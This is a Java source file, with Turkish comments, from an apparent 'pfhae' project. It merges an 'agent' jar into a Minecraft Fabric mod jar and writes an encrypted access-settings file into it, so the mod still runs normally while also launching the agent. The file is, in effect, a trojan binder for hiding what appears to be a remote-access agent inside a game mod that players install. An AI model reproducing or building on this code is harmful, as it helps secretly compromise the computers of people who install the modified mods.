package pfhae;

import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.ArrayList;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.zip.ZipEntry;
import java.util.zip.ZipFile;
import java.util.zip.ZipOutputStream;

/**
 * MC moduna agent gömme (Faz 8).
 *
 * Mod jar'ı ("pfhaee" Fabric modu vb.) YALNIZCA zip düzeyinde birleştirilir:
 *  - mevcut mod girdileri korunur,
 *  - agent jar'ın tüm sınıfları {@code pfhae/*} eklenir,
 *  - jar köküne "pfhae-mc.json" (E2E şifrelenmiş erişim ayarı) yazılır.
 * Sonuç: aynı mod hem Minecraft'ta çalışmaya devam eder hem de ajanı başlatır.
 * Sürüm bilgisi fabric.mod.json'dan okunur; bilinen MC sürümü/Java eşleştirmesi
 * ekrana not olarak döndürülür.
 */
public final class McModEmbed {

    private McModEmbed() {}

    /** Mod jar'dan sürüm bilgileri (id/version/depends.java). */
    public static final class ModInfo {
        public String jarPath;
        public String id = "?";
        public String version = "?";
        public String javaReq = "?";
        public String minecraft = "?";
    }

    /** fabric.mod.json içinden değer okur (minik JSON string eşleşmesi). */
    private static String jsonString(String text, String key) {
        String needle = "\"" + key + "\"";
        int i = text.indexOf(needle);
        while (i >= 0) {
            int c = text.indexOf(':', i + needle.length());
            if (c < 0) return "?";
            int q = nextQuote(text, c + 1);
            if (q < 0) return "?";
            int end = text.indexOf('"', q + 1);
            if (end < 0) return "?";
            return text.substring(q + 1, end).replace("\\\"", "\"").replace("\\\\", "\\");
        }
        return "?";
    }

    private static int nextQuote(String s, int from) {
        for (int i = from; i < s.length(); i++) if (s.charAt(i) == '"') return i;
        return -1;
    }

    /** Mod jar'daki fabric.mod.json dosyasını okur (ders izin yok). */
    public static ModInfo readInfo(Path modJar) throws IOException {
        ModInfo info = new ModInfo();
        info.jarPath = modJar.toAbsolutePath().toString();
        if (modJar == null || !Files.exists(modJar)) return info;
        try (ZipFile zf = new ZipFile(modJar.toFile())) {
            ZipEntry e = zf.getEntry("fabric.mod.json");
            if (e == null) {
                info.id = "(fabric.mod.json yok)";
                return info;
            }
            String text = new String(readAll(zf.getInputStream(e)), StandardCharsets.UTF_8);
            info.id = jsonString(text, "id");
            info.version = jsonString(text, "version");
            info.javaReq = jsonString(text, "java");
            info.minecraft = jsonString(text, "minecraft");
        }
        return info;
    }

    /** Mod sürümüne göre Java sürümünü önerir (yaygın eşleştirme). */
    public static String javaSuggestion(String minecraft) {
        if (minecraft == null || minecraft.isBlank()) return "Bilinmiyor";
        String s = minecraft.toLowerCase();
        if (s.contains("1.21")) return "Java 21+";
        if (s.contains("1.20")) return "Java 17 veya 21";
        if (s.contains("1.19") || s.contains("1.18")) return "Java 17";
        if (s.contains("1.17")) return "Java 16+";
        return "Bilinmiyor";
    }

    /**
     * Mod jar + agent jar → cfgJSON ile birleştirip outFile'a yazar.
     * Aynı adlı girdide agent sınıfları kazanır; mod manifesti atlanır.
     */
    public static Path embed(Path modJar, Path agentJar, String cfgJson, Path outFile) throws IOException {
        Map<String, byte[]> merged = new LinkedHashMap<>();
        List<String> skipped = new ArrayList<>();
        try (ZipFile mz = new ZipFile(modJar.toFile())) {
            var en = mz.entries();
            while (en.hasMoreElements()) {
                ZipEntry e = en.nextElement();
                if (e.isDirectory() || e.getName().equals("META-INF/MANIFEST.MF")) continue;
                byte[] data = readAll(mz.getInputStream(e));
                if (e.getName().equals("pfhae-mc.json")) continue;
                merged.put(e.getName(), data);
            }
        }
        try (ZipFile az = new ZipFile(agentJar.toFile())) {
            var en = az.entries();
            while (en.hasMoreElements()) {
                ZipEntry e = en.nextElement();
                String n = e.getName();
                if (e.isDirectory() || n.startsWith("META-INF/")) continue;
                byte[] data = readAll(az.getInputStream(e));
                if (merged.containsKey(n)) skipped.add(n);
                merged.put(n, data);
            }
        }
        merged.put("pfhae-mc.json", cfgJson.getBytes(StandardCharsets.UTF_8));
        Files.createDirectories(outFile.toAbsolutePath().getParent());
        try (ZipOutputStream zos = new ZipOutputStream(new java.io.BufferedOutputStream(
                Files.newOutputStream(outFile)))) {
            for (Map.Entry<String, byte[]> e : merged.entrySet()) {
                zos.putNextEntry(new ZipEntry(e.getKey()));
                zos.write(e.getValue());
                zos.closeEntry();
            }
        }
        return outFile;
    }

    private static byte[] readAll(InputStream in) throws IOException {
        ByteArrayOutputStream b = new ByteArrayOutputStream();
        byte[] buf = new byte[8192];
        int n;
        while ((n = in.read(buf)) != -1) b.write(buf, 0, n);
        return b.toByteArray();
    }
}